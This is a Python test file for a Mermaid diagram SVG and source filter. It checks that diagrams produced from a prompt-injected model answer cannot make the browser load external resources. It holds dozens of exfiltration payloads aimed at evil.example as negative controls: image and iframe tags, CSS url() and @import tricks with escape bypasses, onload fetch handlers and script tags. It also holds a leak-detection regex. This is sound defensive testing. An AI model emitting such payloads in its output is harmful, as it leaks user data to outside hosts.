"""Mermaid SVG filter (web/ui/mermaid_blocks.js: cleanSvg, secureKeys): a drawn diagram must not make the browser load anything.

Threat (security review H1): a diagram text (from a model answer after a prompt injection) can make the library emit an <image href="https://...">,
a <style> with url(...) / @import, or a style attribute with url(...); the browser then requests that address at once, a way to send data out.
Method: positive control (a plain flowchart SVG with url(#marker), href="#id", a class named "image-node" and normal CSS comes out unchanged),
negative controls = equivalence classes of the carrier: image element (any case, namespace prefix, self-closing and with a body), href and xlink:href
to http / data / protocol-relative, style attribute, presentation attribute (fill, marker-end, filter), <style> text (url, @import, image-set, CSS escapes,
entity-encoded url, CDATA), foreignObject with <img>, <iframe>, <link>, on* handler, <animate> that sets href, <use> to an outside file.
After the filter no element of the result may carry a reference that does not start with "#". Also: the library is initialised with a `secure` list that
holds themeCSS, fontFamily, securityLevel and the library default keys.
Synthetic data only. The real library is exercised in the browser check of the release, not here.
Usage:  python web/test_mermaid_clean.py <empty temp dir>        (needs node on PATH)
"""
import json, re, shutil, subprocess, sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
tmp = Path(sys.argv[1] if len(sys.argv) > 1 else HERE / "_tmp_mclean").resolve()
shutil.rmtree(tmp, ignore_errors=True); tmp.mkdir(parents=True)
fails, passed = [], 0


def check(cond, what, extra=""):
    global passed
    if cond:
        passed += 1; print("ok   ", what)
    else:
        fails.append(what); print("FAIL ", what, str(extra)[:300])


GOOD = ('<svg id="mmd1" viewBox="0 0 100 50" xmlns="http://www.w3.org/2000/svg"><style>#mmd1{font-family:sans-serif;fill:#ccc}'
        '#mmd1 .marker{fill:#333;stroke:#333}#mmd1 .image-node{fill:url(#grad)}/* note */</style><defs><marker id="arrow"><path d="M0,0L5,2.5L0,5z"/></marker>'
        '<linearGradient id="grad"><stop offset="0" stop-color="#fff"/></linearGradient></defs><g class="image-node"><path d="M1,1L9,9" marker-end="url(#arrow)" fill="url(#grad)"/>'
        '<use href="#arrow"/><a href="#node"><text x="1" y="2">A &amp; B</text></a></g>'
        '<foreignObject width="10" height="10"><div xmlns="http://www.w3.org/1999/xhtml" style="display:inline-block;color:red"><span class="nodeLabel"><p>Label</p></span></div></foreignObject></svg>')
BAD = {
    "image element": '<svg><image href="https://evil.example/x?d=SECRET" width="9" height="9"/></svg>',
    "image element upper case with body": '<svg><IMAGE xlink:href="http://evil.example/a">x</IMAGE></svg>',
    "image with namespace prefix": '<svg><svg:image href="https://evil.example/a"/></svg>',
    "href to https on a link": '<svg><a href="https://evil.example/c"><text>x</text></a></svg>',
    "xlink:href to data:": '<svg><use xlink:href="data:image/svg+xml;base64,AAAA"/></svg>',
    "protocol-relative href": '<svg><use href="//evil.example/s.svg#a"/></svg>',
    "use to an outside file": '<svg><use href="http://evil.example/s.svg#a"/></svg>',
    "style attribute url": '<svg><rect style="fill:red;background:url(https://evil.example/b)"/></svg>',
    "style attribute url with quotes and spaces": '<svg><rect style="fill: URL( \'https://evil.example/b\' )"/></svg>',
    "style attribute entity-encoded url": '<svg><rect style="fill:u&#114;l(https://evil.example/b)"/></svg>',
    "presentation attribute filter": '<svg><rect filter="url(https://evil.example/f.svg#x)"/></svg>',
    "marker-end to outside": '<svg><path marker-end="url(http://evil.example/m.svg#a)"/></svg>',
    "style text url": '<svg><style>.a{fill:url("https://evil.example/p")}</style></svg>',
    "style text @import": '<svg><style>@import url(https://evil.example/s.css); @import "https://evil.example/t.css";</style></svg>',
    "style text image-set": '<svg><style>.a{background:image-set("https://evil.example/i.png" 1x)}</style></svg>',
    "style text CSS escape": '<svg><style>.a{background:\\75rl(https://evil.example/e)}</style></svg>',
    "style text comment split": '<svg><style>.a{background:url(/**/https://evil.example/e)}</style></svg>',
    "style in CDATA": '<svg><style><![CDATA[ .a{background:url(https://evil.example/c)} ]]></style></svg>',
    "font-face src": '<svg><style>@font-face{font-family:x;src:url(https://evil.example/f.woff)}</style></svg>',
    "foreignObject img": '<svg><foreignObject><div><img src="https://evil.example/i.png"></div></foreignObject></svg>',
    "foreignObject iframe": '<svg><foreignObject><iframe src="https://evil.example/"></iframe></foreignObject></svg>',
    "foreignObject link": '<svg><foreignObject><link rel="stylesheet" href="https://evil.example/s.css"></foreignObject></svg>',
    "foreignObject div style url": '<svg><foreignObject><div style="background-image:url(https://evil.example/d)">x</div></foreignObject></svg>',
    "event handler": '<svg><rect onload="fetch(\'https://evil.example\')" onclick="x()"/></svg>',
    "animate sets href": '<svg><a href="#x"><animate attributeName="href" to="https://evil.example/z"/></a></svg>',
    "script": '<svg><script>fetch("https://evil.example")</script></svg>',
    "comment hides a tag": '<svg><!--[if x]><image href="https://evil.example/q"><![endif]--></svg>',
    # second security review R2: unclosed url( and CSS escapes
    "style attribute, unclosed url": '<svg><rect style="background:url(\'//evil.example/x"/></svg>',
    "style attribute, unclosed url with a colour after it": '<svg><rect style="fill:red;background:url(//evil.example/x"/></svg>',
    "style text, unclosed url at the end": '<svg><style>.a{fill:red}.b{background:url(\'//evil.example/x</style></svg>',
    "style text, unclosed url, no brace": '<svg><style>.a{background:url(https://evil.example/x</style></svg>',
    "style attribute, CSS escape u\\rl(": '<svg><rect style="background:u\\rl(//evil.example/x)"/></svg>',
    "style attribute, hex escape \\75rl(": '<svg><rect style="background:\\75rl(//evil.example/x)"/></svg>',
    "style attribute, hex escape with space": '<svg><rect style="background:\\75 rl(//evil.example/x)"/></svg>',
    "style text, escaped @import": '<svg><style>\\40import "https://evil.example/x.css";</style></svg>',
    "style attribute, entity-encoded backslash": '<svg><rect style="background:&#92;75rl(//evil.example/x)"/></svg>',
    "table background": '<svg><foreignObject><table background="https://evil.example/t.png"><tr><td>x</td></tr></table></foreignObject></svg>',
    "input type=image": '<svg><foreignObject><input type="image" src="https://evil.example/i.png"></foreignObject></svg>',
    "feImage": '<svg><filter><feImage href="https://evil.example/f.png"/></filter></svg>',
    "form action": '<svg><foreignObject><form action="https://evil.example/p"><button>x</button></form></foreignObject></svg>',
}
SRC_BAD = {
    "image-shaped node": 'flowchart LR\n A@{ img: "https://evil.example/x.png?d=S", label: "p", pos: "t", w: 60, h: 60 } --> B',
    "image-shaped node, image key, single quotes": "flowchart LR\n A@{ image: 'https://evil.example/x.png' } --> B",
    "img tag in a label": 'flowchart LR\n A["<img src=https://evil.example/x.png>"] --> B',
    "upper-case IMG with spaces": 'flowchart LR\n A["< IMG src=x>"] --> B',
    "iframe in a label": 'flowchart LR\n A["<iframe src=https://evil.example/>"] --> B',
    "style tag": 'flowchart LR\n A["<style>@import url(https://evil.example/s.css)</style>"] --> B',
    "css url in a node style": 'flowchart LR\n A --> B\n style A fill:url(https://evil.example/f)',
    "init directive with url": '%%{init: {"themeCSS": ".node{background:url(https://evil.example/t)}"}}%%\nflowchart LR\n A --> B',
    "css import": 'flowchart LR\n classDef x stroke:red;\n %% @import "https://evil.example/s.css"',
    # second security review R2: the bypass strings of the review
    "R2 brace inside a string": 'flowchart LR\n A@{ label: "x}", img: "https://evil.example/x.png" } --> B',
    "R2 quoted img key": 'flowchart LR\n A@{ "img": "https://evil.example/x.png" } --> B',
    "R2 single-quoted image key": "flowchart LR\n A@{ 'image' : 'https://evil.example/x.png' } --> B",
    "R2 img key on a second line": 'flowchart LR\n A@{\n  shape: rect,\n  label: "a",\n  img: "https://evil.example/x.png"\n } --> B',
    "R2 img key, JS-escaped key": 'flowchart LR\n A@{ "i\\u006dg": "https://evil.example/x.png" } --> B',
    "R2 input type=image": 'flowchart LR\n A["<input type=image src=https://evil.example/x.png>"] --> B',
    "R2 table background": 'flowchart LR\n A["<table background=https://evil.example/x.png><tr><td>x"] --> B',
    "R2 feImage": 'flowchart LR\n A["<svg><feImage href=https://evil.example/x.png>"] --> B',
    "R2 a href": 'flowchart LR\n A["<a href=https://evil.example/x>x</a>"] --> B',
    "R2 form action": 'flowchart LR\n A["<form action=https://evil.example/x>"] --> B',
    "R2 div with style": 'flowchart LR\n A["<div style=background:u\\rl(//evil.example/x)>x"] --> B',
    "R2 span with an attribute": 'flowchart LR\n A["<span style=color:red>x</span>"] --> B',
    "R2 CSS escape in a node style": 'flowchart LR\n A --> B\n style A fill:u\\rl(//evil.example/x)',
    "R2 hex CSS escape": 'flowchart LR\n A --> B\n style A fill:\\75rl(//evil.example/x)',
    "R2 \\u0075rl in an init directive": '%%{init: {"flowchart": {"curve": "\\u0075rl(//evil.example/x)"}}}%%\nflowchart LR\n A --> B',
    "R2 entity-encoded tag": 'flowchart LR\n A["&lt;img src=https://evil.example/x&gt;"] --> B',
    "R2 html comment": 'flowchart LR\n A["<!-- x -->"] --> B',
    "R2 unclosed url in a style line": "flowchart LR\n A --> B\n style A fill:red,background:url('//evil.example/x",
}
SRC_GOOD = {
    "plain flowchart": 'flowchart LR\n A[Start] --> B{Choice}\n B -->|yes| C[Done]',
    "words that look similar": 'flowchart LR\n A["image processing step"] --> B["an img: note"]\n B --> C["see https://example.org/docs"]',
    "sequence diagram": 'sequenceDiagram\n Alice->>Bob: Hello\n Bob-->>Alice: Hi',
    "flowchart with br, bold and classDef colours": 'flowchart TD\n A["Line one<br/>line <b>two</b> <i>x</i>"] --> B(("round")):::hot\n classDef hot fill:#f96,stroke:#333,stroke-width:2px,color:#fff;\n style A fill:#f9f,stroke:#333\n linkStyle 0 stroke:#ff3,stroke-width:4px',
    "flowchart with a shape block without an image": 'flowchart LR\n A@{ shape: rect, label: "plain" } --> B@{ shape: diamond, label: "two" }',
    "flowchart with bidirectional arrows": 'flowchart LR\n A <--> B\n B <-- C\n C --o D\n D --x E',
    "class diagram with annotations": 'classDiagram\n class Shape {\n  <<interface>>\n  +draw() void\n }\n Shape <|-- Circle\n class Animal~T~\n Animal : +String name',
    "state diagram with choice": 'stateDiagram-v2\n [*] --> Still\n state c <<choice>>\n Still --> c\n c --> Moving: if x\n Moving --> [*]',
    "gantt": 'gantt\n title Plan\n dateFormat YYYY-MM-DD\n section A\n Task one :a1, 2026-01-01, 30d\n Task two :after a1, 20d',
    "pie": 'pie title Share\n "Cats" : 40\n "Dogs" : 60',
    "ER diagram": 'erDiagram\n CUSTOMER ||--o{ ORDER : places\n ORDER ||--|{ LINE-ITEM : contains\n CUSTOMER { string name }',
    "sequence with note and html-free text": 'sequenceDiagram\n participant A\n A->>B: call (x < 5)\n Note right of B: waits<br/>a bit\n B-->>A: ok',
}
DRIVER = r"""
const stub = require(process.argv[2]); stub.install();
require(process.argv[3]);
const cases = JSON.parse(require("fs").readFileSync(process.argv[4], "utf8"));
const out = {}, src = {};
Object.keys(cases).forEach(k => { out[k] = window.MermaidBlocks.cleanSvg(cases[k]); });
const srcs = JSON.parse(require("fs").readFileSync(process.argv[5], "utf8"));
Object.keys(srcs).forEach(k => { src[k] = window.MermaidBlocks.sourceProblem(srcs[k]); });
process.stdout.write(JSON.stringify({ out: out, src: src, keys: window.MermaidBlocks.secureKeys || null }));
"""
(tmp / "driver.js").write_text(DRIVER, encoding="utf-8")
cases = dict(BAD); cases["__good__"] = GOOD
(tmp / "cases.json").write_text(json.dumps(cases), encoding="utf-8")
(tmp / "srcs.json").write_text(json.dumps(dict(SRC_BAD, **{"GOOD:" + k: v for k, v in SRC_GOOD.items()})), encoding="utf-8")
r = subprocess.run(["node", str(tmp / "driver.js"), str(HERE / "testlib" / "domstub.js"), str(HERE / "ui" / "mermaid_blocks.js"), str(tmp / "cases.json"), str(tmp / "srcs.json")],
                   capture_output=True, text=True, encoding="utf-8", timeout=120)
try:
    R = json.loads(r.stdout)
except Exception:
    R = None
    check(False, "node run: " + (r.stderr or r.stdout)[:300])


def leaks(s):
    """external references left in an SVG string (after decoding the common entity forms)"""
    d = re.sub(r"&#x([0-9a-f]+);?", lambda m: chr(int(m.group(1), 16)), s, flags=re.I)
    d = re.sub(r"&#(\d+);?", lambda m: chr(int(m.group(1))), d).replace("&amp;", "&").replace("&quot;", '"')
    found = []
    if re.search(r"<\s*(\w+:)?(image|img|iframe|link|script|object|embed|animate)\b", d, re.I):
        found.append("loader element")
    for m in re.finditer(r"(?:xlink:)?href\s*=\s*([\"']?)([^\"'\s>]*)", d, re.I):
        if not m.group(2).startswith("#"):
            found.append("href " + m.group(2))
    for m in re.finditer(r"url\s*\(\s*[\"']?\s*([^)\"']*)", d, re.I):
        if not m.group(1).startswith("#"):
            found.append("url(" + m.group(1))
    if re.search(r"@import|image-set|evil\.example|\bon\w+\s*=", d, re.I):
        found.append("import / image-set / host / handler")
    return found


if R:
    good = R["out"]["__good__"]
    check(good == GOOD or (leaks(good) == [] and 'marker-end="url(#arrow)"' in good and 'href="#node"' in good and "#mmd1 .marker" in good and "fill:url(#grad)" in good and "Label" in good and 'class="image-node"' in good),
          "positive control: a plain flowchart SVG keeps its markers, gradients, inner links, CSS, class names and labels", good[:400])
    for k in BAD:
        res = R["out"][k]
        check(leaks(res) == [], "negative control: " + k + " -> no external reference left", (leaks(res), res[:300]))
    for k in SRC_BAD:
        check(R["src"][k] != "", "source filter, negative control: " + k + " -> refused before the library sees it", R["src"][k])
    for k in SRC_GOOD:
        check(R["src"]["GOOD:" + k] == "", "source filter, positive control: " + k + " -> accepted", R["src"]["GOOD:" + k])
    keys = R["keys"] or []
    for k in ("themeCSS", "fontFamily", "altFontFamily", "securityLevel", "secure", "themeVariables", "dompurifyConfig", "startOnLoad", "maxTextSize"):
        check(k in keys, "secure list holds " + k)
src = (HERE / "ui" / "mermaid_blocks.js").read_text(encoding="utf-8")
check("secure: MM_SECURE" in src and "mmCleanSvg(r.svg)" in src and "mmSourceProblem(code)" in src and src.index("mmSourceProblem(code)") < src.index("mermaid.render(id, code)"),
      "wiring: initialize gets the secure list, the source is checked before render, every rendered SVG goes through the filter")
print("%d passed, %d failed" % (passed, len(fails)))
sys.exit(1 if fails else 0)
